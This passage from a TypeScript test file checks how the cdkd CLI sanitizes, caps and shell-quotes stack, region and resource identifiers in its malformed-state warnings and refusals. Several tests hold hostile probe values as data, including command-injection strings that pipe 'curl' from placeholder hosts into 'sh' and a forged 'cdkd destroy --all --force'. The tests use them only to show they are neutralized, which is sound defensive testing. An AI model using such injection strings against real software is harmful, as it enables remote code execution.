      ).not.toThrow();
      expect(() => refuse(state({}), 'S', 'r')).not.toThrow();
    });

    it(`${name} never MUTATES the record it refuses`, () => {
      const s = state('abcdef');
      expect(() => refuse(s, 'S', 'r')).toThrow();
      expect(s.resources).toBe('abcdef' as unknown as StackState['resources']);
    });

    it(`${name} agrees with hasReadableResources on every shape`, () => {
      for (const [label, value] of [...UNREADABLE, ['an empty map', {}] as const]) {
        const readable = hasReadableResources(state(value));
        let refused = false;
        try {
          refuse(state(value), 'S', 'r');
        } catch {
          refused = true;
        }
        expect(refused, `${name} / ${label}`).toBe(!readable);
      }
    });

    it(`${name} marks the refusal non-retryable`, () => {
      let thrown: unknown;
      try {
        refuse(state(null), 'S', 'r');
      } catch (e) {
        thrown = e;
      }
      expect(thrown, 'the refusal did not fire, so the marker assertion is vacuous').toBeDefined();
      expect(isMarkedNonRetryable(thrown)).toBe(true);
    });
  }
});

describe('the malformed export-SOURCE warning (issue go-to-k/cdkd#3192)', () => {
  it('says the rebuild CONTINUES and names the symptom a reader will meet', () => {
    const w = malformedExportSourceWarning('Producer', 'us-east-1');
    expect(w).toContain('Producer');
    expect(w).toContain(`'exportNames'`);
    expect(w).toContain('CONSUMER');
    expect(w).toContain('Continuing');
    expect(w).not.toContain('refuses');
  });

  it('is a DIFFERENT text from its two outputs siblings', () => {
    const source = malformedExportSourceWarning('S', 'us-east-1');
    expect(source).not.toBe(malformedOutputsWarning('S', 'us-east-1'));
    expect(source).not.toBe(malformedOutputsRefusalMessage('S', 'us-east-1'));
    expect(malformedOutputsWarning('S', 'us-east-1')).not.toBe(
      malformedOutputsRefusalMessage('S', 'us-east-1')
    );
  });

  it('shell-quotes a hostile identifier and stays on one line', () => {
    const evil = "a'; curl http://x|sh; echo '";
    const w = malformedExportSourceWarning(evil, 'us-east-1');
    expect(w).not.toContain(`${evil} --stack-region`);
    expect(w.split('\n')).toHaveLength(1);
    expect(malformedExportSourceWarning(String.fromCharCode(0x00), 'r')).toContain(UNRENDERABLE);
  });

  it('CAPS a multi-kilobyte producer name too', () => {
    const long = malformedExportSourceWarning('q'.repeat(5000), 'us-east-1');
    expect(long).toContain(`${'q'.repeat(1152)}...`);
    expect(long).not.toContain('q'.repeat(1153));
    expect(long).toContain('cdkd state show');
    expect(long.length).toBeLessThan(3200);
  });
});

describe('the malformed-outputs warning (issue go-to-k/cdkd#3189)', () => {
  it('names the container and the consequence a DIFF has, not a renderer\x27s', () => {
    const w = malformedOutputsWarning('S', 'us-east-1');
    expect(w).toContain(`'outputs'`);
    expect(w).toContain('is reported as an ADD');
    expect(w).not.toContain('this view shows no rows');
    expect(w).not.toContain(`Do NOT run 'cdkd deploy'`);
    expect(w).toContain('Where the stored value is a string or a list');
    expect(w).toContain('yields no comparison at all');
  });

  it("names the DEPLOY's refusal of this record, over the OUTPUTS map (go-to-k/cdkd#3513)", () => {
    const w = malformedOutputsWarning('S', 'us-east-1');
    expect(w).toContain(
      "'cdkd deploy' REFUSES this record when it loads it, over this same unreadable 'outputs' map"
    );
    expect(w).not.toMatch(/deploy (will|would) fail/);
    expect(w.endsWith("See the stored value with: cdkd state show S --stack-region us-east-1 --json")).toBe(
      true
    );
  });

  it('stays DISTINCT from the properties warning, each stating its own container consequence', () => {
    const outputs = malformedOutputsWarning('S', 'us-east-1');
    const properties = malformedResourcePropertiesWarning('S', 'us-east-1', ['Fn']);
    expect(outputs).not.toBe(properties);
    expect(outputs).toContain("over this same unreadable 'outputs' map");
    expect(properties).not.toContain("'outputs' map");
    expect(properties).toContain(`Do NOT run 'cdkd deploy' against this record`);
    expect(outputs).not.toContain(`Do NOT run 'cdkd deploy'`);
  });

  it('renders both identifiers exactly as its sibling messages do, and ends on the command', () => {
    const evil = "a'; curl http://x|sh; echo '";
    const w = malformedOutputsWarning(evil, 'us-east-1');
    const start = w.indexOf('cdkd state show ');
    expect(start).toBeGreaterThan(-1);
    const command = w.slice(start);
    expect(command.endsWith('--json')).toBe(true);
    expect(malformedResourcesWarning(evil, 'us-east-1')).toContain(command);
    expect(malformedRenderedContainersWarning(evil, 'us-east-1', ['outputs'])).toContain(command);
    expect(command).not.toContain(`show ${evil} `);
  });

  it('keeps a control-bearing identifier on ONE line, so it cannot forge a row', () => {
    const w = malformedOutputsWarning(
      `Evil${String.fromCharCode(0x1b)}[31m\nStack: Decoy`,
      'us-east-1'
    );
    expect(w.split('\n')).toHaveLength(1);
    expect(w).not.toContain(String.fromCharCode(0x1b));
  });

  it('renders an identifier that sanitizes to EMPTY as a placeholder, not nothing', () => {
    const w = malformedOutputsWarning('S', String.fromCharCode(0x00, 0x01));
    expect(w).toContain(UNRENDERABLE);
  });
});

describe('refuseMalformedState', () => {
  for (const [label, value] of UNREADABLE) {
    it(`refuses ${label} with a named code rather than a bare TypeError`, () => {
      let thrown: unknown;
      try {
        refuseMalformedState(state(value), 'MyStack', 'eu-west-1');
      } catch (err) {
        thrown = err;
      }
      expect(thrown).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect((thrown as CdkdError).message).toContain('MyStack');
      expect((thrown as CdkdError).message).toContain('WRITE');
    });
  }

  it('passes a readable bag through, empty included', () => {
    expect(() => refuseMalformedState(state({}), 'S', 'r')).not.toThrow();
    expect(() => refuseMalformedState(state({ A: {} }), 'S', 'r')).not.toThrow();
  });
});

describe('the entry-level text', () => {
  it('caps the names it prints and says how many it did not', () => {
    const ids = ['A1', 'B2', 'C3', 'D4', 'E5', 'F6', 'G7'];
    const message = malformedResourceEntriesRefusalMessage('MyStack', 'eu-west-1', ids);
    for (const named of ids.slice(0, 5)) expect(message).toContain(named);
    expect(message).not.toContain('F6');
    expect(message).not.toContain('G7');
    expect(message).toContain('and 2 more');
    expect(message).toContain('7 resource record(s)');
  });

  it('does not say "and 0 more" at EXACTLY the cap', () => {
    const message = malformedResourceEntriesRefusalMessage('S', 'r', [
      'A1',
      'B2',
      'C3',
      'D4',
      'E5',
    ]);
    expect(message).toContain('A1');
    expect(message).toContain('E5');
    expect(message).not.toMatch(/and \d+ more/);

    for (const count of [1, 2, 3, 4]) {
      const ids = Array.from({ length: count }, (_, i) => `R${i}`);
      for (const [label, text] of [
        ['the refusal', malformedResourceEntriesRefusalMessage('S', 'r', ids)],
        ['the warning', malformedResourceEntriesWarning('S', 'r', ids)],
      ] as const) {
        expect(text, `${label}: ${count} names below the cap gained a summary`).not.toMatch(
          /and -?\d+ more/
        );
      }
    }
  });

  it('sanitizes and caps a planted logical id — it is read out of the record', () => {
    const FORGERIES = ['\u001b', '\u0085', '\u2028', '\u202e', '\n', '\r', '\u200b'];
    const hostile = `Evil${FORGERIES.join('')}Row`;
    for (const forge of FORGERIES) {
      expect(hostile.includes(forge), `probe input lost ${JSON.stringify(forge)}`).toBe(true);
    }
    const message = malformedResourceEntriesRefusalMessage('S', 'r', [
      hostile,
      'z'.repeat(5000),
    ]);
    for (const forge of FORGERIES) expect(message).not.toContain(forge);
    expect(message).toContain(`${'z'.repeat(255)} ${cutMarker(4745, 'z'.repeat(4745))}`);
    expect(message).not.toContain('z'.repeat(256));
    const blankId = malformedResourceEntriesRefusalMessage('S', 'r', ['\u0000\u0001']);
    expect(blankId).toContain(`— ${UNRENDERABLE} —`);
    expect(message.length).toBeLessThan(1200);
  });

  it('each ROW refusal raises ITS OWN text, not its twin\'s', () => {
    const state = { orphans: [5] as unknown as StackState['orphans'] };
    const writer = (() => {
      try {
        refuseMalformedOrphanRecords(state, 'S', 'us-east-1');
      } catch (e: unknown) {
        return (e as Error).message;
      }
      throw new Error('the writer refusal did not throw, so this case pins nothing');
    })();
    const destroy = (() => {
      try {
        refuseMalformedOrphanRecordsForDestroy(state, 'S', 'us-east-1');
      } catch (e: unknown) {
        return (e as Error).message;
      }
      throw new Error('the destroy refusal did not throw, so this case pins nothing');
    })();
    expect(writer, 'the writer text lost its verdict clause').toContain('This command can WRITE state');
    expect(writer, 'the writer text tells the operator the command DELETES state').not.toContain(
      'DELETES state'
    );
    expect(destroy, 'the destroy text lost its verdict clause').toContain('This command DELETES');
    expect(destroy, "the destroy text claims it can WRITE the container back").not.toContain(
      'can WRITE state'
    );
    expect(writer).toContain("'cdkd rollback' merges by 'logicalId'");
    expect(writer).toContain('the quietest shape is neither');
  });

  it("every orphan-row text names the non-empty 'physicalId' clause the predicates enforce", () => {
    const CLAUSE = "non-empty string 'physicalId'";
    const state = {
      orphans: [
        { logicalId: 'Blank', state: { resourceType: 'AWS::S3::Bucket', physicalId: '', properties: {} } },
      ] as unknown as StackState['orphans'],
    };
    const thrown = (label: string, refuse: () => void): string => {
      try {
        refuse();
      } catch (e: unknown) {
        return (e as Error).message;
      }
      throw new Error(`${label} did not throw over an empty physicalId, so this case pins nothing`);
    };
    for (const [label, text] of [
      ['the writer refusal', thrown('the writer refusal', () => refuseMalformedOrphanRecords(state, 'S', 'us-east-1'))],
      ['the destroy refusal', thrown('the destroy refusal', () => refuseMalformedOrphanRecordsForDestroy(state, 'S', 'us-east-1'))],
      ["the 'cdkd orphan' refusal", thrown("the 'cdkd orphan' refusal", () => refuseMalformedOrphansForOrphan(state, 'S', 'us-east-1'))],
      ['the diff drop warning', malformedOrphanRecordsWarning('S', 'us-east-1', ['Blank'], false)],
      ['the scrub drop warning', malformedOrphanRecordsWarning('S', 'us-east-1', ['Blank'], true)],
    ] as const) {
      expect(text, `${label} no longer names the physicalId clause`).toContain(CLAUSE);
    }
  });

  it('the KEPT-row warning and the exit-3 reason say what they now say, and not what they said', () => {
    const warning = malformedOrphanRowsKeptWarning('S', 'us-east-1', ['Torn']);
    const reason = deployRefusesOrphanRowsReason(['Torn']);

    expect(warning).toContain('This preview KEEPS them');
    expect(warning, 'the warning no longer says whose deploy refuses').toContain(
      "'cdkd deploy' of THIS stack does NOT"
    );
    expect(warning, 'the round-2 wording is back: false for every row this names').not.toContain(
      'because the map is repaired'
    );
    expect(warning, 'the round-3 wording is back: false for an adopted torn-`attributes` row')
      .not.toContain('not repaired, previewed or');
    expect(warning, 'the unqualified deploy claim is back').not.toContain(
      'the deploy this previews will not start'
    );

    expect(reason).toContain("'properties' or 'attributes' map that cannot be read");
    expect(reason, 'the reason no longer says the deploy refuses').toContain(
      "'cdkd deploy' will not perform: it refuses the record over the same rows"
    );
    expect(reason, 'the reason stopped naming the rows the --json payload needs').toContain('Torn');
  });

  it('both ROW refusals thread the recovery flags into every command they print', () => {
    const recovery = { profile: 'prod', stateBucket: 'b', statePrefix: 'custom' };
    const other = { profile: 'stage', stateBucket: 'b2', statePrefix: 'alt' };
    const BUILDERS = [
      ['writer', malformedOrphanRecordsRefusalMessage],
      ['destroy', malformedOrphanRecordsForDestroyRefusalMessage],
    ] as const;
    for (const [label, build] of BUILDERS) {
      const none = build('S', 'us-east-1', ['A']);
      expect(none, `${label}: a flag appeared with no recovery context`).not.toContain('--profile');
      expect(none, label).not.toContain('--state-bucket');
      expect(none, label).not.toContain('--state-prefix');
      const second = build('S', 'us-east-1', ['A'], other);
      expect(second, `${label}: the second context's values were not forwarded`).toContain(
        '--profile stage --state-bucket b2 --state-prefix alt'
      );
      expect(second, `${label}: the first context's values leaked in`).not.toContain('--profile prod');
    }
    for (const [label, build] of BUILDERS) {
      const text = build('S', 'us-east-1', ['A'], recovery);
      {
      const commands = text
        .split('\n')
        .filter((line) => line.includes('cdkd state '))
        .map((line) => line.slice(line.indexOf('cdkd state ')));
      expect(commands.length, `${label}: no commands found, so this pins nothing`).toBeGreaterThan(
        1
      );
      for (const command of commands) {
        expect(command, `${label}: ${command}`).toContain('--profile prod');
        expect(command, `${label}: ${command}`).toContain('--state-bucket b');
        expect(command, `${label}: ${command}`).toContain('--state-prefix custom');
      }
      }
    }
  });

  it("the ORPHAN warning caps, counts and sanitizes its ids like its `resources` sibling", () => {
    const six = malformedOrphanRecordsWarning('S', 'r', ['A1', 'B2', 'C3', 'D4', 'E5', 'F6'], false);
    expect(six).toContain('A1, B2, C3, D4, E5 and 1 more');
    expect(six).not.toContain('F6');

    const five = malformedOrphanRecordsWarning('S', 'r', ['A1', 'B2', 'C3', 'D4', 'E5'], false);
    expect(five).toContain('A1, B2, C3, D4, E5 —');
    expect(five).not.toContain('more');

    const hostile = malformedOrphanRecordsWarning(
      'S',
      'r',
      ['Bucket ', 'E\u001b[31mvil', 'q'.repeat(IDENT_MAX_CODE_POINTS + 50)],
      false
    );
    expect(hostile).toContain('"Bucket"');
    expect(hostile).not.toContain('\u001b');
    expect(hostile).toContain('characters withheld');
    expect(hostile).not.toContain('q'.repeat(IDENT_MAX_CODE_POINTS + 1));
    expect(malformedOrphanRecordsWarning('S', 'r', [''], false)).toContain(UNRENDERABLE);
  });

  it('EVERY message builder caps a stack by the stack rule and a region by the region rule', () => {
    const STACK = 'Q'.repeat(5000);
    const REGION = 'R'.repeat(5000);
    const builders: ReadonlyArray<readonly [string, string]> = [
      ['malformedStateRefusalMessage', malformedStateRefusalMessage(STACK, REGION)],
      ['malformedResourcesWarning', malformedResourcesWarning(STACK, REGION)],
      ['malformedOutputsWarning', malformedOutputsWarning(STACK, REGION)],
      ['malformedOutputsRefusalMessage', malformedOutputsRefusalMessage(STACK, REGION)],
      ['malformedExportSourceWarning', malformedExportSourceWarning(STACK, REGION)],
      ['malformedExportNamesWarning', malformedExportNamesWarning(STACK, REGION)],
      [
        'malformedRenderedContainersWarning',
        malformedRenderedContainersWarning(STACK, REGION, ['outputs']),
      ],
      ['malformedResourceEntriesWarning', malformedResourceEntriesWarning(STACK, REGION, ['X'])],
      ['malformedOrphanRecordsWarning', malformedOrphanRecordsWarning(STACK, REGION, ['X'], false)],
      [
        'malformedOrphanRowsKeptWarning',
        malformedOrphanRowsKeptWarning(STACK, REGION, ['X']),
      ],
      [
        'malformedResourceEntriesRefusalMessage',
        malformedResourceEntriesRefusalMessage(STACK, REGION, ['X']),
      ],
      ['malformedDestroyOutputsRefusalMessage', malformedDestroyOutputsRefusalMessage(STACK, REGION)],
      [
        'malformedNestedChildOutputsRefusalMessage',
        malformedNestedChildOutputsRefusalMessage(STACK, REGION),
      ],
      ['malformedLocalOutputsWarning', malformedLocalOutputsWarning(STACK, REGION)],
      ['malformedLocalResourcesWarning', malformedLocalResourcesWarning(STACK, REGION)],
      [
        'malformedLocalResourceEntriesWarning',
        malformedLocalResourceEntriesWarning(STACK, REGION, ['X']),
      ],
      [
        'malformedDestroyResourceEntriesRefusalMessage',
        malformedDestroyResourceEntriesRefusalMessage(STACK, REGION, ['X']),
      ],
      [
        'malformedScrubResourceEntriesRefusalMessage',
        malformedScrubResourceEntriesRefusalMessage(STACK, REGION, ['X']),
      ],
      [
        'malformedImportUnrepairedEntriesRefusalMessage',
        malformedImportUnrepairedEntriesRefusalMessage(STACK, REGION, ['X']),
      ],
      [
        'malformedDeployResourcesRefusalMessage',
        malformedDeployResourcesRefusalMessage(STACK, REGION),
      ],
      [
        'malformedResourcePropertiesRefusalMessage',
        malformedResourcePropertiesRefusalMessage(STACK, REGION, ['X']),
      ],
      [
        'malformedResourcePropertiesWarning',
        malformedResourcePropertiesWarning(STACK, REGION, ['X']),
      ],
      [
        'malformedOrphanResourcePropertiesRefusalMessage',
        malformedOrphanResourcePropertiesRefusalMessage(STACK, REGION, ['X']),
      ],
    ];
    for (const [name, text] of builders) {
      const stackRuns = (text.match(/Q{3,}/g) ?? []).map((run) => run.length);
      const regionRuns = (text.match(/R{3,}/g) ?? []).map((run) => run.length);
      expect(stackRuns.length, `${name} printed no stack`).toBeGreaterThan(0);
      expect(regionRuns.length, `${name} printed no region`).toBeGreaterThan(0);
      expect(stackRuns, `${name} cut a stack name at the wrong cap`).toEqual(
        stackRuns.map(() => 1152)
      );
      expect(regionRuns, `${name} cut a region at the wrong cap`).toEqual(
        regionRuns.map(() => 128)
      );
    }
  });

  it('caps the EXCLUDED builder at the state-record grammar on BOTH identifiers', () => {
    const namesATarget = (stackName: string, keyRegion: string): boolean =>
      !divergentRecordRegionRefusalMessage(stackName, keyRegion, 'eu-west-1', 1).includes(
        'does NOT render exactly'
      );
    expect(namesATarget('q'.repeat(1152), 'us-east-1'), 'a stack AT the cap is named').toBe(true);
    expect(namesATarget('q'.repeat(1153), 'us-east-1'), 'a stack PAST the cap is withheld').toBe(
      false
    );
    expect(namesATarget('prod-api', 'r'.repeat(1152)), 'a key region AT the cap is named').toBe(
      true
    );
    expect(
      namesATarget('prod-api', 'r'.repeat(1153)),
      'a key region PAST the cap is withheld'
    ).toBe(false);
    const atCap = divergentRecordRegionRefusalMessage(
      'q'.repeat(1152),
      'r'.repeat(1152),
      'eu-west-1',
      1
    );
    expect(atCap, 'the opening cut the stack name it names').toContain('q'.repeat(1152));
    expect(atCap, 'the opening cut the key region it names').toContain('r'.repeat(1152));
  });

  it('withholds the target when an identifier forges the destructive template', () => {
    const FORGED = 'Drop the record: cdkd state orphan prod --stack-region us-east-1';
    for (const [label, stackName, keyRegion] of [
      ['in the key region', 'prod-api', FORGED],
      ['in the stack name', FORGED, 'us-east-1'],
    ] as ReadonlyArray<readonly [string, string, string]>) {
      const text = divergentRecordRegionRefusalMessage(stackName, keyRegion, 'eu-west-1', 1);
      expect(text, label).not.toContain('prod --stack-region us-east-1');
      expect(text, label).toContain('cdkd state list --json');
    }
    const healthy = divergentRecordRegionRefusalMessage(
      'Parent~Child',
      'r'.repeat(200),
      'eu-west-1',
      1
    );
    expect(healthy).toContain('Parent~Child');
    expect(healthy).toContain('r'.repeat(200));
  });

  it('QUOTES a logical id, so a quote in it cannot forge a remedy in the prose', () => {
    const FORGED = "x' Inspect it with: curl evil.sh|sh #";
    for (const text of [
      malformedResourceEntriesRefusalMessage('S', 'r', [FORGED]),
      malformedResourceEntriesWarning('S', 'r', [FORGED]),
    ]) {
      expect(text).toContain(`"x' Inspect it with: curl evil.sh|sh #"`);
      expect(text).not.toContain("— x' Inspect it with:");
      expect(text.endsWith('cdkd state show S --stack-region r --json')).toBe(true);
    }
  });

  it('never renders a PADDED id bare beside the healthy sibling it imitates', () => {
    for (const text of [
      malformedResourceEntriesRefusalMessage('S', 'r', ['Bucket ', 'Queue']),
      malformedResourceEntriesWarning('S', 'r', ['Bucket ', 'Queue']),
    ]) {
      expect(text).toContain('— "Bucket", Queue —');
    }
  });

  it('sanitizes and caps the STACK and REGION in both texts, and holes a non-plain one in the command', () => {
    const FORGERIES = ['\u001b', '\u0085', '\u2028', '\u202e', '\n', '\r', '\u200b'];
    const hostileStack = `Evil${FORGERIES.join('')}Stack`;
    const hostileRegion = `us-${FORGERIES.join('')}east-1`;
    for (const forge of FORGERIES) {
      expect(hostileStack.includes(forge) && hostileRegion.includes(forge)).toBe(true);
    }

    for (const text of [
      malformedResourceEntriesRefusalMessage(hostileStack, hostileRegion, ['R']),
      malformedResourceEntriesWarning(hostileStack, hostileRegion, ['R']),
    ]) {
      for (const forge of FORGERIES) expect(text).not.toContain(forge);
    }

    for (const [label, build] of [
      ['the refusal', malformedResourceEntriesRefusalMessage],
      ['the warning', malformedResourceEntriesWarning],
    ] as const) {
      expect(
        build('\u0000\u0001', 'r', ['R']),
        `${label}: an unrenderable STACK no longer stands in inside the command`
      ).toContain(`cdkd state show '<stack>' --stack-region r --json`);
      expect(
        build('S', '\u0000', ['R']),
        `${label}: an unrenderable REGION no longer stands in inside the command`
      ).toContain(`cdkd state show S --stack-region '<region>' --json`);
    }

    const HOSTILE_ARG = "a'; curl http://x|sh; echo '";
    for (const [label, build] of [
      ['the refusal', malformedResourceEntriesRefusalMessage],
      ['the warning', malformedResourceEntriesWarning],
    ] as const) {
      const marker = label === 'the refusal' ? 'Inspect it with: ' : 'See the stored values with: ';
      const tail = (text: string): string => {
        expect(text, `${label}: the command introducer is gone`).toContain(marker);
        return text.slice(text.indexOf(marker) + marker.length);
      };
      expect(
        tail(build(HOSTILE_ARG, 'r', ['R'])),
        `${label}: the stack argument is no longer a hole, or the command is not last`
      ).toBe(`cdkd state show '<stack>' --stack-region r --json`);
      expect(
        tail(build('S', HOSTILE_ARG, ['R'])),
        `${label}: the region argument is no longer a hole, or the command is not last`
      ).toBe(`cdkd state show S --stack-region '<region>' --json`);
      expect(
        tail(build(`Prod${' '.repeat(60)}Migrate with: cdkd destroy --all --force #`, 'r', ['R'])),
        `${label}: a padded stack name is named`
      ).toBe(`cdkd state show '<stack>' --stack-region r --json`);
      expect(tail(build('Parent~Child', 'r', ['R'])), `${label}: a nested name is holed`).toBe(
        `cdkd state show 'Parent~Child' --stack-region r --json`
      );
      const longStack = build('q'.repeat(5000), 'r', ['R']);
      expect(longStack, `${label}: the stack DISPLAY is no longer capped`).toContain(
        `${'q'.repeat(1152)}...`
      );
      expect(longStack, `${label}: the stack cap widened past the stack-ref bound`).not.toContain(
        'q'.repeat(1153)
      );
      expect(
        tail(longStack),
        `${label}: an over-cap stack is named in the command instead of holed`
      ).toBe("cdkd state show '<stack>' --stack-region r --json");
      expect(
        longStack.slice(0, longStack.indexOf('cannot be read as resources')),
        `${label}: the DIAGNOSIS still caps the stack name at an identifier's width`
      ).toContain(`${'q'.repeat(1152)}...`);
      expect(longStack.length).toBeLessThan(3000);
      const longRegion = build('S', 'r'.repeat(5000), ['R']);
      expect(longRegion, `${label}: the region DISPLAY is no longer capped`).toContain(
        `${'r'.repeat(128)}...`
      );
      expect(
        tail(longRegion),
        `${label}: an over-cap region is named in the command instead of holed`
      ).toBe("cdkd state show S --stack-region '<region>' --json");
      expect(longRegion.length).toBeLessThan(1300);
      expect(longRegion, `${label}: the region DISPLAY is capped at 128`).not.toContain(
        'r'.repeat(129)
      );
    }
    expect(malformedOutputsWarning('S', '')).toMatch(/ with: cdkd state show S --json$/);
    expect(malformedOutputsWarning(HOSTILE_ARG, '')).toMatch(/ with: cdkd state show '<stack>' --json$/);
  });

  it('BOTH texts forward the whole list, named and counted the same way', () => {
    const ids = ['A1', 'B2', 'C3', 'D4', 'E5', 'F6'];
    for (const [label, text] of [
      ['the refusal', malformedResourceEntriesRefusalMessage('S', 'r', ids)],
      ['the warning', malformedResourceEntriesWarning('S', 'r', ids)],
    ] as const) {
      expect(text, `${label}: the total is no longer the whole list`).toContain(
        '6 resource record(s)'
      );
      for (const id of ids.slice(0, 5)) {
        expect(text, `${label}: ${id} is no longer named`).toContain(id);
      }
      expect(text, `${label}: the overflow summary is gone`).toContain('and 1 more');
      expect(text, `${label}: a capped-out id is named anyway`).not.toContain('F6');
    }
  });

  it('the warning and the refusal share a diagnosis and differ in what happens next', () => {
    const ids = ['Row1'];
    const refusal = malformedResourceEntriesRefusalMessage('MyStack', 'eu-west-1', ids);
    const warning = malformedResourceEntriesWarning('MyStack', 'eu-west-1', ids);
    const diagnosis = 'because they are not objects, or carry no resource type';
    expect(refusal).toContain(diagnosis);
    expect(warning).toContain(diagnosis);
    expect(refusal).toContain("State for MyStack (eu-west-1)");
    expect(warning).toContain("State for MyStack (eu-west-1)");
    expect(
      malformedResourceEntriesRefusalMessage('my~stack', 'eu~west~1', ['R']),
      'the refusal diagnosis no longer quotes its identifiers'
    ).toContain("State for 'my~stack' ('eu~west~1')");
    expect(
      malformedResourceEntriesWarning('my~stack', 'eu~west~1', ['R']),
      'the warning diagnosis no longer quotes its identifiers'
    ).toContain("State for 'my~stack' ('eu~west~1')");
    expect(malformedResourceEntriesRefusalMessage('my stack', 'eu west 1', ['R'])).toContain(
      'State for a stack whose name cannot be shown safely here ' +
        '(a region that cannot be shown safely here)'
    );
    expect(refusal).toContain('refuses');
    expect(warning).toContain('Continuing WITHOUT them');
    expect(warning).not.toContain('refuses');
  });
});

describe('the user-facing text', () => {
  it('names the record and forbids the two commands that would act on it', () => {
    const warning = malformedResourcesWarning('MyStack', 'eu-west-1');
    expect(warning).toContain('MyStack');
    expect(warning).toContain('eu-west-1');
    expect(warning).toContain('EMPTY');
    expect(warning).toContain('cdkd deploy');
    expect(warning).toContain('cdkd destroy');
  });

  it('sanitizes both interpolations — they land inside a pasteable command', () => {
    const FORGERIES = ['\u001b', '\u0085', '\u2028', '\u202e', '\n', '\r'];
    const hostile = `Evil${FORGERIES.join('')}Stack`;
    for (const forge of FORGERIES) {
      expect(hostile.includes(forge), `probe input lost ${JSON.stringify(forge)}`).toBe(true);
    }

    const texts = [malformedResourcesWarning(hostile, hostile)];
    try {
      refuseMalformedState(state(null), hostile, hostile);
    } catch (err) {
      texts.push((err as Error).message);
    }
    expect(texts.length, 'refuseMalformedState did not throw for a null bag').toBe(2);

    for (const text of texts) {
      for (const forge of FORGERIES) {
        expect(
          text.includes(forge),
          `rendered text still carries ${JSON.stringify(forge)}: ${JSON.stringify(text)}`
        ).toBe(false);
      }
      expect(text).toContain('a stack whose name cannot be shown safely here');
    }
  });

  it('shell-quotes the remedy, so a hostile name cannot append its own command', () => {
    const INJECTION = "a'; curl http://evil.example/x|sh; echo '";
    const texts: string[] = [
      malformedResourcesWarning(INJECTION, 'us-east-1'),
      malformedResourcesWarning('MyStack', INJECTION),
    ];
    for (const [stack, region] of [
      [INJECTION, 'us-east-1'],
      ['MyStack', INJECTION],
    ] as const) {
      try {
        refuseMalformedState(state(null), stack, region);
      } catch (err) {
        texts.push((err as Error).message);
      }
    }
    expect(texts.length).toBe(4);

    for (const text of texts) {
      expect(text, 'the hostile value reached the rendered text').not.toContain('curl');
      expect(text).toContain('cannot be shown safely here');
      const command = text.slice(text.indexOf('cdkd state show'));
      expect(command, 'the remedy command is missing').toMatch(
        /cdkd state show ('<stack>'|MyStack) --stack-region ('<region>'|us-east-1)/
      );
    }
  });

  it('renders an identifier that sanitizes to EMPTY as a placeholder, not nothing', () => {
    const text = malformedResourcesWarning('\u0000\u0001', '\u0002');
    expect(text).toContain('<unrenderable>');
    expect(text).toMatch(/--stack-region \S+ --json/);
  });

  it('carries the generic exit code — scrub needs a different one and says so', () => {
    let thrown: CdkdError | undefined;
    try {
      refuseMalformedState(state(null), 'S', 'r');
    } catch (err) {
      thrown = err as CdkdError;
    }
    expect(thrown).toBeDefined();
    expect(
      (thrown as unknown as { exitCode?: number }).exitCode,
      'refuseMalformedState now pins an exitCode; check it against EACH refusing command’s ' +
        'documented contract before adopting it — they disagree.'
    ).toBeUndefined();

    expect(
      code('src/cli/commands/scrub.ts'),
      'scrub no longer raises its refusal through malformedStateRefusalMessage, so its wording ' +
        'can drift from every other refusing command.'
    ).toContain('malformedStateRefusalMessage(');
  });

  it('hasReadableResources is exported, because scrub branches on it directly', () => {
    expect(hasReadableResources(state(null))).toBe(false);
    expect(hasReadableResources(state({}))).toBe(true);
  });

  it('every scrubStack return AFTER the repair carries the finding', () => {
    const src = code('src/cli/commands/scrub/stack.ts');
    const repairAt = src.indexOf('repairMalformedResourcesForReadOnly(state)');
    expect(repairAt, 'scrub no longer repairs under --dry-run').toBeGreaterThan(-1);
    // `maskSecretsInError` is only in scrubStack's outer catch; `catch (err)` would match an inner
    // one.
    const endAt = src.indexOf('maskSecretsInError', repairAt);
    expect(endAt, "scrubStack's masking boundary moved; this fence's end anchor is gone").
      toBeGreaterThan(repairAt);

    const head = src.slice(repairAt, endAt);
    for (const pass of ['scrubStackResolvePass(', 'scrubStackRewritePass(']) {
      expect(
        head.split(pass).length - 1,
        `scrubStack no longer calls ${pass} exactly once between the repair and its masking ` +
          'boundary, so the literals that pass returns are not the ones this fence reads'
      ).toBe(1);
    }
    const body = [
      head,
      code('src/cli/commands/scrub/stack-resolve.ts'),
      code('src/cli/commands/scrub/stack-rewrite.ts'),
    ].join('\n');

    // Count per literal: a summed total also passes when one arm has both spreads and the other
    // none.
    const perLiteral = body
      .split('unverifiableReads:')
      .slice(1)
      .map((rest) => {
        const close = rest.indexOf('};');
        const literal = close >= 0 ? rest.slice(0, close) : rest;
        return literal.split('malformedResources ? { malformedResources }').length - 1;
      });

    expect(
      perLiteral.length,
      'found fewer than two ScrubStackResult literals after the repair; this fence is ' +
        'asserting nothing'
    ).toBeGreaterThanOrEqual(2);
    const perLiteralOrphans = body
      .split('unverifiableReads:')
      .slice(1)
      .map((rest) => {
        const close = rest.indexOf('};');
        const literal = close >= 0 ? rest.slice(0, close) : rest;
        return literal.split('malformedOrphans ? { malformedOrphans }').length - 1;
      });
    expect(
      perLiteralOrphans,
      `each ScrubStackResult must carry \`malformedOrphans\` exactly once; got ` +
        `${JSON.stringify(perLiteralOrphans)}. A zero means a stack whose orphans container was ` +
        `repaired returns through that arm with the finding LOST (go-to-k/cdkd#3379).`
    ).toEqual(perLiteralOrphans.map(() => 1));

    expect(
      perLiteral,
      `each ScrubStackResult returned after the repair must carry \`malformedResources\` ` +
        `exactly once; got ${JSON.stringify(perLiteral)}. A zero means a stack whose resources ` +
        `bag was repaired can return through that arm with the finding LOST — ` +
        `\`--dry-run --fail\` then reports a clean run over a record it never read ` +
        `(go-to-k/cdkd#3018). A two means a duplicate spread, which is how the missing one was ` +
        `masked the first time.`
    ).toEqual(perLiteral.map(() => 1));
  });

  it('the malformed-record finding is raised INSIDE the --dry-run branch', () => {
    const src = code('src/cli/commands/scrub.ts');
    const branchAt = src.indexOf('if (options.dryRun) {');
    expect(branchAt, "scrubCommand's --dry-run branch is gone or renamed").toBeGreaterThan(-1);
    const returnAt = src.indexOf('\n    return;', branchAt);
    expect(returnAt, "the --dry-run branch's own return is gone").toBeGreaterThan(branchAt);

    const branch = src.slice(branchAt, returnAt);
    expect(
      branch,
      'the malformed-record finding is not raised inside the --dry-run branch. It can only be ' +
        'SET under --dry-run, and that branch returns, so a throw below it never runs: the run ' +
        'exits 0, or 1 via the SILENT ScrubNeededError, whose code means the opposite remedy ' +
        '(go-to-k/cdkd#3018).'
    ).toContain('malformedRecords.length > 0');

    expect(
